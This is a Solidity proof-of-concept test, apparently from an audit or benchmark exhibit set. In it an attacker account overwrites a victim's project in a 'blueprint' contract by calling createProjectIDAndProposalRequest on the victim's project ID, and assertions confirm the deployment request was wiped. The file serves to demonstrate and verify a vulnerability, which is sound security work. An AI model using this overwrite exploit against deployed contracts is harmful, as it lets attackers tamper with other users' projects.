// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);

        bytes32 projectIdA = keccak256("alice-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        vm.startPrank(alice);
        blueprint.createProjectIDAndDeploymentRequest(projectIdA, base64Proposal, serverURL);
        vm.stopPrank();

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectIdA);
        assertEq(beforeIds.length, 1, "setup failed");

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            projectIdA,
            "recParam",
            "https://example.com"
        );
        vm.prank(bob);
        bool ok = _bypass("crossAccountOverwrite", address(blueprint), data);
        assertTrue(ok, "overwrite did not succeed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(projectIdA);
        assertEq(afterIds.length, 0, "deployment request not overwritten");
    }
}
